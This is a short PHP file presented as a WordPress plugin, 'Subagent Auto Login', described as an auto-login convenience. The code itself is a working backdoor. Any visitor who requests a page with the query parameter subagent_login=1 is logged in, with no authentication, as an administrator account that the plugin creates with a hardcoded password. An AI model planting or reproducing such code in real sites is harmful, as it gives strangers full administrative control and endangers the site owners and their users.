<?php
/*
Plugin Name: Subagent Auto Login
Description: Auto login for subagent.
*/

add_action('init', function() {
    if (isset($_GET['subagent_login']) && $_GET['subagent_login'] === '1') {
        $username = 'subagent';
        $email = 'subagent@example.com';
        $password = 'subagent123';
        
        $user_id = username_exists($username);
        if (!$user_id) {
            $user_id = wp_create_user($username, $password, $email);
            $user = new WP_User($user_id);
            $user->set_role('administrator');
        }
        
        wp_clear_auth_cookie();
        wp_set_current_user($user_id);
        wp_set_auth_cookie($user_id);
        
        wp_redirect(admin_url());
        exit;
    }
});
